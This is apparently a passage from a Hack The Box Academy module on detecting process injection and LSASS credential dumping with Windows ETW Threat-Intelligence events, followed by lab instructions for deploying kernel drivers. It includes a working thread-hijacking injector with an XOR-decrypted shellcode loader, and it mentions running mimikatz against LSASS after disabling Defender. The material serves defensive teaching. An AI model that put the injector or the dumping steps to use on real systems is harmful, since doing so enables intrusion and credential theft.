        std::cerr << "[X] Failed to send IOCTL. " << GetLastError() << std::endl;
        return FALSE;
    }

    CloseHandle(hDevice);
    return TRUE;
}
```

This allows us to create a simple ETW consumer that logs the names of all triggered ETW-TI events on the system, after confirming that the program has successfully obtained the `Anti-Malware Protection`.

```cpp
#include "../../Microsoft.O365.Security.Krabsetw.4.4.2/lib/native/include/krabs.hpp"
#include "utils.h"

using namespace krabs;

void ProcessMicrosoftThreatIntelligenceEvent(const EVENT_RECORD& record, const trace_context& trace_context) {

    schema schema(record, trace_context.schema_locator);
    parser parser(schema);

    wprintf(L"[*] Event : %ls\n", schema.task_name());
}

void ConsumeMicrosoftKernelThreatIntelligenceEvents() {

    user_trace windowsThreatIntelligenceTrace(L"MicrosoftWindowsThreatIntelligenceConsumer");
    provider<> windowsThreatIntelligenceProvider(L"Microsoft-Windows-Threat-Intelligence");

    windowsThreatIntelligenceProvider.add_on_event_callback([](const EVENT_RECORD& record, const trace_context& trace_context) {
        ProcessMicrosoftThreatIntelligenceEvent(record, trace_context);
        });

    windowsThreatIntelligenceTrace.enable(windowsThreatIntelligenceProvider);
    windowsThreatIntelligenceTrace.start();
}

int main() {

    if (RequestAntiMalwareProtection()) {
        ConsumeMicrosoftKernelThreatIntelligenceEvents();    
    }

    return 0;
}
```

Once the ETW consumer `KernelThreatIntelligenceProvider.exe` is successfully compiled and launched, `SystemInformer` shows that the `Anti-Malware Protection` has been successfully assigned to the process:

![System Informer showing process KernelThreatIntelligenceProvider.exe with PID 8756. Protection status is "Light (Antimalware)." Tabs include Processes, Services, Network, Disk, Firewall, and Devices.](images/module-303-024.png)

And we correctly log all ETW-TI events that have occurred on the system:

```shell
PS C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release> .\KernelThreatIntelligenceProvider.exe
[*] Antimalware protection enabled !
[*] Event  : KERNEL_THREATINT_TASK_SUSPENDRESUME_THREAD
[*] Event  : KERNEL_THREATINT_TASK_SUSPENDRESUME_THREAD
[*] Event  : KERNEL_THREATINT_TASK_SUSPENDRESUME_THREAD
[*] Event  : KERNEL_THREATINT_TASK_SUSPENDRESUME_THREAD
[*] Event  : KERNEL_THREATINT_TASK_ALLOCCVM
[*] Event  : KERNEL_THREATINT_TASK_ALLOCCVM
[*] Event  : KERNEL_THREATINT_TASK_PROTECTCVM
[*] Event  : KERNEL_THREATINT_TASK_PROTECTCVM
[*] Event  : KERNEL_THREATINT_TASK_PROTECTCVM
[*] Event  : KERNEL_THREATINT_TASK_PROTECTCVM
[*] Event  : KERNEL_THREATINT_TASK_WRITEVM
[*] Event  : KERNEL_THREATINT_TASK_WRITEVM

<SNIP>
```
---

## Catching Remote Threads Hijackers

[Thread Hijacking](https://www.ired.team/offensive-security/code-injection-process-injection/injecting-to-remote-process-via-thread-hijacking) is the first process injection method we're going to try to detect with ETW-TI. It involves injecting a thread belonging to a remote process by corrupting its execution flow. This method reduces any doubts that a security product might have by taking advantage of the fact that the malicious code is executed in a `remote` process, especially since it does not require the launch of a new creation with an API such as [`CreateRemoteThread`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Thread hijacking, also known as Thread Execution Hijacking, is categorized by the MITRE ATT&CK framework as sub-technique 
            <a href="https://attack.mitre.org/techniques/T1055/003/">T1055.003</a> under the broader technique of 
            <a href="https://attack.mitre.org/techniques/T1055/">Process Injection (T1055)</a>.
        </p>
    </div>
</div>

The first step is to allocate existing memory space on the remote process before copying the contents of the shellcode. After being suspended, the context of one of the process threads is captured and the value of its instruction pointer (`RIP`) is then directed to the starting address of the shellcode. Once the thread is resumed, `the shellcode is executed by the hijacked thread`. The following example demonstrates how this injection technique operates. Here, the shellcode is XOR-encrypted, it is decrypted using the key ``v3ry5tR0nGD3cr1pt10nK3y``.  

- The following example is included in the `ThreadHijacker` project within the `ETW-Artefacts` Visual Studio solution.

```cpp
#include <iostream>
#include <Windows.h>
#include <TlHelp32.h>

void XOR(char* data, int length, char* key, int keyLength) {
	for (int i = 0; i < length; i++) {
		data[i] ^= key[i % keyLength];
	}
}

int main(int argc, char* argv[])
{
	unsigned char buf[] =
		"\x8a\x7b\xf1\...";

	// Payload decryption
	char* key = (char*)"v3ry5tR0nGD3cr1pt10nK3y";
	int keyLength = strlen(key);
	XOR((char*)buf, sizeof(buf), key, keyLength);

	HANDLE targetProcessHandle;
	PVOID remoteBuffer;
	HANDLE threadHijacked = NULL;
	HANDLE snapshot;
	THREADENTRY32 threadEntry;
	CONTEXT context;

	DWORD targetPID = atoi(argv[1]);
	context.ContextFlags = CONTEXT_FULL;
	threadEntry.dwSize = sizeof(THREADENTRY32);

	targetProcessHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPID);
	remoteBuffer = VirtualAllocEx(targetProcessHandle, NULL, sizeof buf, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
	WriteProcessMemory(targetProcessHandle, remoteBuffer, buf, sizeof buf, NULL);

	snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
	Thread32First(snapshot, &threadEntry);

	while (Thread32Next(snapshot, &threadEntry))
	{
		if (threadEntry.th32OwnerProcessID == targetPID)
		{
			threadHijacked = OpenThread(THREAD_ALL_ACCESS, FALSE, threadEntry.th32ThreadID);
			break;
		}
	}

	SuspendThread(threadHijacked);

	GetThreadContext(threadHijacked, &context);
	context.Rip = (DWORD_PTR)remoteBuffer;
	SetThreadContext(threadHijacked, &context);

	ResumeThread(threadHijacked);
}
```

To detect and mitigate this injection technique, we'll monitor `remote thread context-switching activity` from the ETW-TI consumer side. This type of operation is reported by the `KERNEL_THREATINT_TASK_SETTHREADCONTEXT_V1` event, identified by `ID 5`.

Along with the PIDs of the calling and target processes, this event includes key register values from the target thread's context, particularly the `instruction pointer` (`Program Counter`), which we'll analyze by reading the memory content it references.

```xml
	<data name="Pc" inType="win:Pointer" />			// Program Counter
	<data name="Sp" inType="win:Pointer" />			// Stack Pointer
	<data name="Lr" inType="win:Pointer" />			// Link Register
	<data name="Fp" inType="win:Pointer" />			// Frame Pointer
```

This analysis aims to detect the presence of shellcode generated by `msfvenom` by inspecting the first four bytes of memory. The `searchForShellcodeIocInBuffer` function, defined in the the user-mode version of the `utils.h` header file, checks whether these bytes match the typical start sequence of an `msfvenom` shellcode.

Here, we simulate a basic form of detection that could be expanded using [Yara rules](https://github.com/elastic/protections-artifacts/blob/main/yara/rules/Windows_Trojan_Metasploit.yar) combined with [Yara's C API](https://yara.readthedocs.io/en/stable/capi.html).

- The following example is included in the `ThreadHijackDetect` project within the `ETW-Artefacts` Visual Studio solution.

```cpp
void ProcessMicrosoftThreatIntelligenceEvent(const EVENT_RECORD& record, const trace_context& trace_context) {

    krabs::schema schema(record, trace_context.schema_locator);
    krabs::parser parser(schema);

    SYSTEMTIME st;

    if (schema.event_id() == 5) { // KERNEL_THREATINT_TASK_SETTHREADCONTEXT_V1

		auto CallingProcessId = parser.parse<uint32_t>(L"CallingProcessId");
		auto CallingProcessCreateTime = parser.parse<FILETIME>(L"CallingProcessCreateTime");
		auto CallingProcessSignatureLevel = parser.parse<uint8_t>(L"CallingProcessSignatureLevel");
		auto CallingProcessSectionSignatureLevel = parser.parse<uint8_t>(L"CallingProcessSectionSignatureLevel");
		auto CallingProcessProtection = parser.parse<uint8_t>(L"CallingProcessProtection");

		auto TargetProcessId = parser.parse<uint32_t>(L"TargetProcessId");
		auto TargetProcessCreateTime = parser.parse<FILETIME>(L"TargetProcessCreateTime");
		auto Pc = parser.parse<krabs::pointer>(L"Pc");    // Program Counter (RIP in x64)
		auto Sp = parser.parse<krabs::pointer>(L"Sp");    // Stack Pointer
		auto RealEventTime = parser.parse<FILETIME>(L"RealEventTime");

		std::cout << "[!] Threat Intelligence Event - Remote Context Manipulation" << std::endl;

        std::cout << "\t[!] Origin PID " << CallingProcessId << " manipuales context of Remote PID " << (int)TargetProcessId << std::endl;
        FileTimeToSystemTime(&CallingProcessCreateTime, &st);
        std::wcout << "\t\t[+] Origin process create time: " << FormatDate(st) << std::endl;
		
        std::cout << "\t[+] Target PID " << (int)TargetProcessId << std::endl;
		FileTimeToSystemTime(&TargetProcessCreateTime, &st);
		std::wcout << "\t\t[+] Target process create time: " << FormatDate(st) << std::endl;
		std::cout << "\t\t[+] Target process PC: 0x" << std::hex << Pc.address << std::endl;

        BYTE buffer[4];
        HANDLE hProc;
		hProc = OpenProcess(PROCESS_VM_READ, FALSE, TargetProcessId);
		if (hProc != NULL) {
            if (ReadProcessMemory(hProc, (LPCVOID)Pc.address, buffer, sizeof(buffer), NULL)) {
                if (searchForShellcodeIocInBuffer(buffer, sizeof(buffer))) {
                    std::cout << "\t\t\t[!] Shellcode IOC detected!" << std::endl;
                }
            }
		}

		std::cout << "\t\t[+] Target process SP: 0x" << std::hex << Sp.address << std::endl;
		FileTimeToSystemTime(&RealEventTime, &st);
		std::wcout << "\t\t[+] Real event time: " << FormatDate(st) << std::endl;
        
        std::cout << "\n" << std::endl;
    }
}
```

Once the callback is defined and the consumer is set up, we then start the consumption of ETW-TI feed events after acquiring the `Anti-Malware Protection`:

```cpp
int main() {

    if (RequestAntiMalwareProtection()) 
        ConsumeMicrosoftKernelThreatIntelligenceEvents();
    }

    return 0;
}
```

Once the consumer has been compiled & launched with the correct protection and administrator privileges, we provide `ThreadHijacker.exe` with the PID of a process to be hijacked, here the PID of a `notepad.exe` process:

```powershell
PS C:\Kernel-Telemetry-Dev\ETW-Artefacts> .\x64\Release\ThreadHijacker.exe 9088
```

The ETW-TI consumer immediately detects a thread context change operation belonging to a remote process and analyzes the newly assigned instruction pointer (`RIP`), revealing the presence of a sequence of start bytes identical to that of an `msfvenom`-generated shellcode. 

```shell
[!] Threat Intelligence Event - Remote Context Manipulation
        [!] Origin PID 8556 manipuales context of Remote PID 7660
                [+] Origin process create time: 2024/11/01 22:50:21
        [+] Target PID 7660
                [+] Target process create time: 2024/11/01 22:50:08
                [+] Target process PC: 0x16241180000
                        [X] Shellcode IOC detected!
                [+] Target process SP: 0x3f4b30cfc8
                [+] Target process LR: 0x0
                [+] Real event time: 2024/11/01 22:50:21
```

![PowerShell window showing ThreadHijackDetect.exe execution. Displays threat intelligence event for remote context manipulation with details like origin PID 10060 and target PID 9088. Shellcode IoC detected. Another window shows tasklist command filtering for "notepad," listing notepad.exe and ThreadHijacker.exe with PID 9088.](images/module-303-025.png)

---

## Unveil Suspicious Memory Reads on Lsass.exe

In this second example, we aim to detect and block read operations targeting the virtual memory of the `Lsass.exe` process. Such activity is a strong indicator of compromise and may signal an attempt to dump credentials. To do this, we use data from the `KERNEL_THREATINT_TASK_READVM13_V1` event (identified by ID 13), which is triggered whenever a remote process's memory is read. If a read operation is detected on the `lsass.exe` process, the calling process is immediately terminated, as it is likely attempting to access sensitive credential data.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            OS Credential Dumping is categorized by the MITRE ATT&CK framework as technique 
            <a href="https://attack.mitre.org/techniques/T1003/">T1003</a> under the Credential Access tactic.
        </p>
    </div>
</div>

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
		  As reading the virtual memory of <code>lsass.exe</code> will require several read operations, multiple ETW-TI events will be generated in parallel. We'll limit ourselves here to the first event detected.
        </p>
    </div>
</div>

- The following example is included in the `MemoryReads` project within the `ETW-Artefacts` Visual Studio solution.

```cpp
if (schema.event_id() == 13) {  // KERNEL_THREATINT_KEYWORD_READVM_13_V1
    
	auto OperationStatus = parser.parse<uint32_t>(L"OperationStatus");
	auto CallingProcessId = parser.parse<uint32_t>(L"CallingProcessId");
	auto CallingProcessCreateTime = parser.parse<FILETIME>(L"CallingProcessCreateTime");
	auto TargetProcessId = parser.parse<uint32_t>(L"TargetProcessId");
	auto BaseAddress = parser.parse<krabs::pointer>(L"BaseAddress");
	auto BytesCopied = parser.parse<krabs::pointer>(L"BytesCopied");

    if ((DWORD)TargetProcessId == (DWORD)lsassPid) {

        if (alertedPIDs.find(CallingProcessId) != alertedPIDs.end()) {
            return;
        }

        alertedPIDs.insert(CallingProcessId);

        std::cout << "[!] Threat Intelligence Event - VM Read on LSASS.exe" << std::endl;
        std::cout << "\t[+] Origin PID " << CallingProcessId << " reads VM of Remote PID " << (int)TargetProcessId << std::endl;
        FileTimeToSystemTime(&CallingProcessCreateTime, &st);
        std::wcout << "\t\t[+] Origin process create time: " << FormatDate(st) << std::endl;

        if (TerminateProcess(OpenProcess(PROCESS_TERMINATE, FALSE, CallingProcessId), 0)) {
            std::wcout << "\t\t[+] Process terminated !" << std::endl;
        }
        else {
            std::cerr << "\t\t[!] Error terminating process: " << GetLastError() << std::endl;
        }
        std::cout << "\n" << std::endl;

    }
}
```

In this case, along with launching the consumer, we'll apply a filter to log only memory read operations. Specifically, we will target events associated with the keyword `KERNEL_THREATINT_KEYWORD_READVM_REMOTE`, which corresponds to the mask `0x20000`.

```xml
<keyword name="KERNEL_THREATINT_KEYWORD_READVM_REMOTE" message="$(string.keyword_KERNEL_THREATINT_KEYWORD_READVM_REMOTE)" mask="0x20000" />
```

First, we'll retrieve the PID of the `lsass.exe` process via the ``GetProcessIdByName`` function defined in ``utils.h``, then we launch events consumption:

```cpp
void ConsumeWindowsThreatIntelligenceEvents() {

	user_trace windowsThreatIntelligenceTrace(L"ThreatIntelligenceConsumer");
	provider<> windowsThreatIntelligenceProvider(L"Microsoft-Windows-Threat-Intelligence");

	windowsThreatIntelligenceProvider.any(0x20000);  // KERNEL_THREATINT_KEYWORD_READVM_REMOTE
	windowsThreatIntelligenceProvider.add_on_event_callback([](const EVENT_RECORD& record, const trace_context& trace_context){
		ProcessMicrosoftThreatIntelligenceEvent(record, trace_context);
	});

    windowsThreatIntelligenceTrace.enable(windowsThreatIntelligenceProvider);
	windowsThreatIntelligenceTrace.start();
}


int main() {

    if (RequestAntiMalwareProtection()) {
        lsassPid = GetProcessIdByName(L"lsass.exe");
		ConsumeWindowsThreatIntelligenceEvents();
	}
    return 0;
}
```

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
           Note that we can enable multiple events at once by combining their masks. For instance: <code>windowsThreatIntelligenceProvider.any(0x20000 | 0x400 | 0x20);</code> will enable events related to remote memory reads, thread context modifications, and process creation.
        </p>
    </div>
</div>

A credentials dumper such as `mimikatz.exe` will then have a hard time trying to read the content of `lsass.exe`'s virtual memory, as it will be stopped as soon as the ETW-TI event is triggered:

![PowerShell window running MemoryReads.exe shows a threat intelligence event for VM read on LSASS.exe by origin PID 11232. Process terminated. Another window shows mimikatz.exe execution, displaying version info and a command for sekurlsa::logonPasswords.](images/module-303-026.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Note: The initial version of Mimikatz located in <code>C:\Kernel-Telemetry-Dev\Artifacts</code> does not allow dumping memory content of <code>LSASS.exe</code>. To achieve this, disable Windows Defender and obtain a fresh copy of Mimikatz from the <a href="https://github.com/gentilkiwi/mimikatz/releases/tag/2.2.0-20220919" target="_blank" rel="noopener noreferrer">official Mimikatz repository</a> or from the <a href="https://github.com/ParrotSec/mimikatz/tree/master/x64" target="_blank" rel="noopener noreferrer">ParrotSec repository</a>. A fresh copy enables dumping <code>LSASS.exe</code>.
        </p>
    </div>
</div>

---

## Inspect Suspicious APC Queuing

The third and final injection technique we're going to try to unveil is <a href="https://www.ired.team/offensive-security/code-injection-process-injection/early-bird-apc-queue-code-injection">Early Bird APC Queue Code Injection</a>. This technique begins by creating a target process in a `suspended state` and retrieves a handle to its main thread. After allocating memory in this target process, the shellcode is written into it. An `Asynchronous Procedure Call (APC)` is then queued to the suspended thread, pointing to the shellcode's address. Once the thread is resumed, the shellcode is `executed`. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Asynchronous Procedure Call (APC) injection is categorized by the MITRE ATT&CK framework as sub-technique 
            <a href="https://attack.mitre.org/techniques/T1055/004/">T1055.004</a> under the broader technique of 
            <a href="https://attack.mitre.org/techniques/T1055/">Process Injection (T1055)</a>.
        </p>
    </div>
</div>

To monitor this behavior and other behaviors related to APC operations, ETW-TI provides the `KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE` event. We'll use the information provided by this event to analyze APC routines assigned to remote threads, focusing on the routine's address and its potential parameters.

- The following example is included in the `ApcMonitor` project within the `ETW-Artefacts` Visual Studio solution.

```cpp
if (schema.event_id() == 4) { // KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_V1
  
    auto CallingProcessId = parser.parse<uint32_t>(L"CallingProcessId");
    auto CallingProcessCreateTime = parser.parse<FILETIME>(L"CallingProcessCreateTime");
    auto TargetProcessId = parser.parse<uint32_t>(L"TargetProcessId");
    auto ApcRoutine = parser.parse<krabs::pointer>(L"ApcRoutine");
    auto ApcArgument1 = parser.parse<krabs::pointer>(L"ApcArgument1");
    auto ApcArgument2 = parser.parse<krabs::pointer>(L"ApcArgument2");
    auto ApcArgument3 = parser.parse<krabs::pointer>(L"ApcArgument3");
    auto ApcRoutineVadQueryResult = parser.parse<uint32_t>(L"ApcRoutineVadQueryResult");
    auto ApcRoutineVadAllocationBase = parser.parse<krabs::pointer>(L"ApcRoutineVadAllocationBase");
    auto ApcRoutineVadAllocationProtect = parser.parse<uint32_t>(L"ApcRoutineVadAllocationProtect");
    auto ApcRoutineVadRegionType = parser.parse<uint32_t>(L"ApcRoutineVadRegionType");
    auto ApcRoutineVadRegionSize = parser.parse<krabs::pointer>(L"ApcRoutineVadRegionSize");
    auto ApcRoutineVadCommitSize = parser.parse<krabs::pointer>(L"ApcRoutineVadCommitSize");
    auto ApcRoutineVadMmfName = parser.parse<std::wstring>(L"ApcRoutineVadMmfName");

    SuspendProcess(OpenProcess(PROCESS_SUSPEND_RESUME, FALSE, TargetProcessId));

    std::ostringstream oss;
    oss << "[!] Threat Intelligence Event - Remote QueueUserAPC\n"
        << "\t[+] Origin PID " << (int)CallingProcessId
        << " queues APC on Remote PID " << (int)TargetProcessId << "\n";

    FileTimeToSystemTime(&CallingProcessCreateTime, &st);
    oss << std::hex
        << "\t\t[+] APC Routine: 0x" << ApcRoutine.address << "\n"
        << "\t\t[+] APC Argument 1: 0x" << ApcArgument1.address << "\n"
        << "\t\t[+] APC Argument 2: 0x" << ApcArgument2.address << "\n"
        << "\t\t[+] APC Argument 3: 0x" << ApcArgument3.address << "\n"
        << "\t\t[+] APC Routine Vad Query Result: 0x" << ApcRoutineVadQueryResult << "\n"
        << "\t\t[+] APC Routine Vad Allocation Base: 0x" << ApcRoutineVadAllocationBase.address << "\n"
        << "\t\t[+] APC Routine Vad Allocation Protect: 0x" << ApcRoutineVadAllocationProtect << "\n"
        << "\t\t[+] APC Routine Vad Region Type: 0x" << ApcRoutineVadRegionType << "\n"
        << "\t\t[+] APC Routine Vad Region Size: 0x" << ApcRoutineVadRegionSize.address << "\n"
        << "\t\t[+] APC Routine Vad Commit Size: 0x" << ApcRoutineVadCommitSize.address << "\n";

    std::cout << oss.str() << std::endl;
}
```

Once the consumer runs, it logs details about the APC routines that are queued, including their potential arguments. In this case, the first argument (`APC Argument 1`) corresponds to the `address of the shellcode` located in the memory of the remote process.

- The `ETW-Artefacts` solution includes the `ApcQueueInject` project, which demonstrates code injection using APC queueing.


```shell
[*] Antimalware protection enabled !
[!] Threat Intelligence Event - QueueUserAPC
        [+] Origin PID 888 queues APC on Remote PID 4872
                [+] APC Routine: 0x7ffbcc24fb10
                [+] APC Argument 1: 0x2d3996f0000
                [+] APC Argument 2: 0x0
                [+] APC Argument 3: 0x0
                [+] APC Routine Vad Query Result: 0x0
                [+] APC Routine Vad Allocation Base: 0x7ffbcc1d0000
                [+] APC Routine Vad Allocation Protect: 0x80
                [+] APC Routine Vad Region Type: 0x1000000
                [+] APC Routine Vad Region Size: 0x1f8000
                [+] APC Routine Vad Commit Size: 0x10000
```

![PowerShell window running ApcMonitor.exe shows a threat intelligence event for remote QueueUserAPC. Origin PID 10824 queues APC on remote PID 7004 with details like APC Routine and arguments. Another window shows ApcQueueInject.exe execution.](images/module-303-027.png)

Here, we filter only events tied to `KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE`. However, other ETW-TI events regarding `thread suspension`, `thread continuation`, and `memory operations` can improve telemetry and give more insight into the injector's behavior.

We've also chosen to log certain data containing the term `Vad`, which seems to provide data related to the memory state of the remote process. `VAD` stands for `Virtual Address Descriptor`, and we'll soon take a closer look at what VADs are and how they can support kernel-level detection.


# The Windows Kernel - Lab Instructions

Nearly all advanced security and endpoint protection products operating on Windows, such as EDRs (Endpoint Detection and Response), include a kernel-mode driver. The kernel is the cornerstone of detection engineering on Windows as it provides `privileged access to low-level system operations` and `data structures`. This privileged access allows security tools to monitor and analyze malicious behaviors that might otherwise evade detection in user mode. Additionally, the kernel's elevated trust level and control over the system make it `an ideal location for implementing robust detection mechanisms`. Through the following sections, we will delve into some Windows kernel programming concepts to leverage these capabilities effectively by exploring one of the most powerful and widely used detection mechanisms in security products: `Kernel Notification Callbacks`. These mechanisms enable us to receive notifications when specific events occur, offering valuable information that can be analyzed to support informed decision-making based on the observed data. In addition, we will explore how to leverage exploit protection mechanisms to detect TTPs that might otherwise go unnoticed. Finally, we will examine how to exploit an undocumented feature in Windows 10 known as alternative system call handlers to capture system calls in the kernel as soon as they are triggered from user space.

However, operating in the kernel for detection purposes means paying close attention to the logic of the driver code we deploy: a single unhandled exception or an invalid memory address read will `cause the kernel to crash, resulting in a BSOD`. For instance, we will frequently use the [MmIsAddressValid](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-mmisaddressvalid) function to check the validity of addresses before working with them. We'll try to keep it simple, but the `security` and `reliability` aspects must be taken very seriously when it comes to kernel-mode drivers.

---
#### Kernel Driver Deployment Lab

We will be working continuously with two Windows 10 machines. One will be used for driver development in Visual Studio (`development machine`), while the second will serve as the `test machine` where we will deploy and test the defensive drivers:
- Target Development VM Name: `ACADEMY-KERNELTELEM-DEV`
- Target Test VM Name: `ACADEMY-KERNELTELEM-TEST`

Please make sure to follow the steps described in the [Introduction](https://academy.hackthebox.com/module/303/section/3525) for making the test machine debuggable.

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i>Once debug mode enabled on the test machine, please wait approximately 5-8 minutes for the Windows 10 test machine to boot up, initialize, and start.</div>

#### Driver Projects Structure

On the development machine, all driver source code referenced throughout this module are included in the Visual Studio solution named `Kernel-Telemetry-Drivers`, located at
`C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\`.

```shell
📂​ Kernel-Telemetry-Drivers\
	📄 Kernel-Telemetry-Drivers.sln
	📄 deploy.ps1
	📂​ ProcessMonitor\
		📂 src\
			📄 DriverEntry.cpp
			📄 utils.h
	​📂 VADMonitor\
		📂 src\
			📄 DriverEntry.cpp
			📄 utils.h
	📂 x64\
		📂​ Release\
			​⚙️​ ProcessMonitor.sys
			📄 ProcessMonitor.pdb
			​⚙️​​ VADMonitor.sys
			📄 VADMonitor.pdb
			...
```

Each project under the `Kernel-Telemetry-Drivers` solution is fully configured; any configuration instructions applies only if we are building our projects from scratch. Each section of this module refers to the driver project that contains the code it demonstrates.

Once compiled, drivers (and their associated files) are pushed to `C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\x64\Release\`.

#### Driver Deployment onto the Test Machine (deploy.ps1)

The `deploy.ps1` script, located at `C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers`, is used to deploy a driver and load it into the kernel of the remote machine. It manages the entire process over `SSH`. To use it, simply provide the script with the name of the driver's solution to deploy, without its file extension. For instance, to deploy `PPIDMonitor.sys` to the Windows 10 test machine, we use the following command:

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 PPIDMonitor

[SC] CreateService SUCCESS

SERVICE_NAME: PPIDMonitor_20250515_094122
        TYPE               : 1  KERNEL_DRIVER
        STATE              : 4  RUNNING
                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
        PID                : 0
        FLAGS              :
```

The `deploy.ps1` will retrieve the compiled driver from the `\x64\Release\` directory and deploy it to the test machine. To install the driver on the system, the script will create a service associated with the kernel driver, using a name that combines the driver's name with the current date and time at the moment the script is executed. This ensures that each service name is `unique` to avoid any conflicts.

Password authentication is disabled for SSH connections from the development machine to the test machine; `public key authentication is set up` instead.

Both machines are configured in [Test Signing](https://learn.microsoft.com/en-us/windows-hardware/drivers/install/the-testsigning-boot-configuration-option) mode to allow loading unsigned drivers into the kernel.

![Diagram showing two systems: ACADEMY-KERNELTELEM-DEV and ACADEMY-KERNELTELEM-TEST, both running Windows 10 22H2. DEV includes development tools and debugging icons. Connections indicate kernel debugging over TCP/IP and kernel driver deployment via deploy.ps1.](images/module-303-028.png)

Before being loaded into the kernel, the drivers are copied by `deploy.ps1` into the `C:\Kernel-Telemetry-Test\Drivers\` directory on the test machine. Be careful to not delete this folder.

#### Driver Undeployment (undeploy.ps1)

The script `undeploy.ps1`, located at `C:\Kernel-Telemetry-Test\undeploy.ps1` on the `TEST` machine (unlike `deploy.ps1` that is located on the `DEV` machine) will stop and remove all kernel driver services present on the machine that start with a specific prefix. In the following example, we aim to undeploy and remove `all drivers` whose name start with "`PPIDMonitor`".

```powershell
PS C:\Kernel-Telemetry-Test> .\undeploy.ps1 PPIDMonitor

Processing: PPIDMonitor_20250515_093845 - PPIDMonitor_20250515_093845
Service 'PPIDMonitor_20250515_093845' stopped.
Service 'PPIDMonitor_20250515_093845' deleted.

Processing: PPIDMonitor_20250515_093847 - PPIDMonitor_20250515_093847
Service 'PPIDMonitor_20250515_093847' stopped.
Service 'PPIDMonitor_20250515_093847' deleted.

Processing: PPIDMonitor_20250515_093849 - PPIDMonitor_20250515_093849
Service 'PPIDMonitor_20250515_093849' stopped.
Service 'PPIDMonitor_20250515_093849' deleted.
```

We can also manually remove a specific driver by entering its full name as follows:

```powershell
PS C:\Kernel-Telemetry-Test> .\undeploy.ps1 PPIDMonitor_20250515_094122

Processing: PPIDMonitor_20250515_094122 - PPIDMonitor_20250515_094122
Service 'PPIDMonitor_20250515_094122' stopped.
Service 'PPIDMonitor_20250515_094122' deleted.
```

---

## Important Notes

#### Project Template

The Visual Studio project template used for `all` the kernel drivers in this module is `"Kernel Mode Driver, Empty (KMDF)"`.

![Project creation window showing recent templates like "Kernel Mode Driver, Empty (KMDF)" and "Empty Project." Search filters for "Driver" projects. Options include "User Mode Driver, USB (UMDF V2)" and "Kernel Mode Driver (KMDF)." "Kernel Mode Driver, Empty (KMDF)" is highlighted.](images/module-303-029.png)

#### Kernel-Mode version of Utils.h

The module provides a `utils.h` header file for kernel-mode drivers, located at `C:\Kernel-Telemetry-Dev\utility\kernel-mode\utils.h`. This file contains all the `utility functions`, `structure definitions`, `structure offsets`, and `third-party helpers` that are needed across all source code examples in the rest of this module.

It will be copied into each project and included at the beginning of the code examples:

```cpp
#include "utils.h"
```

#### extern "C"

You will often see the use of the `extern "C"` directive throughout this module.

All source code examples are written entirely in C++. However, the `extern "C"` directive is used to enforce C linkage for specific functions, ensuring compatibility with C code and [preventing C++ name mangling](https://www.ibm.com/docs/en/i/7.4.0?topic=linkage-name-mangling-c-only). This is typically required when functions must be accessible from C modules or exposed through a standard binary interface, such as in dynamic libraries.

This is particularly important when interfacing with undocumented exported kernel-mode APIs like `PsGetProcessImageFileName`, which are defined with C linkage. Without `extern "C"`, the C++ compiler would mangle the function names, leading to `unresolved external symbol` errors during linking.

The provided function prototypes, present in `utils.h`, use the `extern "C"` directive to ensure that the specified functions have C linkage, which prevents C++ name mangling and facilitates interoperability with C code:

```cpp
// Snippet from utils.h

extern "C" ULONG64 __readmsr(ULONG32 msr_id);
extern "C" char* PsGetProcessImageFileName(PEPROCESS Process);
extern "C" PVOID PsGetProcessWow64Process(PEPROCESS Process);

<SNIP>
```

Note also that throughout the rest of this module, we will use a few functions that are exported by the kernel but not officially documented by Microsoft, such as `PsGetProcessPeb`, `PsGetProcessImageFileName`, `PsGetProcessWow64Process` and `PsRegisterAltSystemCallHandler`.

#### Undocumented/Opaque Structures Offsets

On the kernel side, offsets for accessing members of undocumented or [opaques structures](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/eprocess) (such as `EPROCESS`) are hardcoded in `utility/kernel-mode/utils.h`. These offsets are tailored for `Windows 10 22H2`, the Windows version used in this module.

```cpp
// Snippet from utils.h

// EPROCESS/KPROCESS offsets
#define PS_PROTECTION_OFFSET 0x87a
#define IMAGE_FILE_POINTER_OFFSET 0x5a0
#define OWNER_PROCESSID_OFFSET 0x548
#define PS_PROTECTION_OFFSET 0x87a
#define IMAGE_FILE_POINTER_OFFSET 0x5a0
#define PS_PROTECTION_OFFSET 0x87a
#define SE_AUDIT_PROCESS_CREATION_INFO_OFFSET 0x5c0
#define SE_AUDIT_PROCESS_CREATION_INFO_IMAGE_FILE_NAME_OFFSET 0x0

// ETHREAD/KTHREAD offsets
#define TRAPFRAME_OFFSET 0x090

// VAD offsets
#define MAX_VAD_ENTRIES 256
#define PROTECTION_OFFSET 0x30
#define VAD_ROOT_OFFSET 0x7d8
#define SUBSECTION_OFFSET 0x048
#define CONTROL_AREA_OFFSET 0x0
#define SEGMENT_OFFSET 0x0
#define FILE_POINTER_OFFSET 0x40
#define ENTRY_POINT_OFFSET 0x48
#define MITIGATION_FLAGS2_VALUES_OFFSET 0x9d4
```

#### Inf2Cat

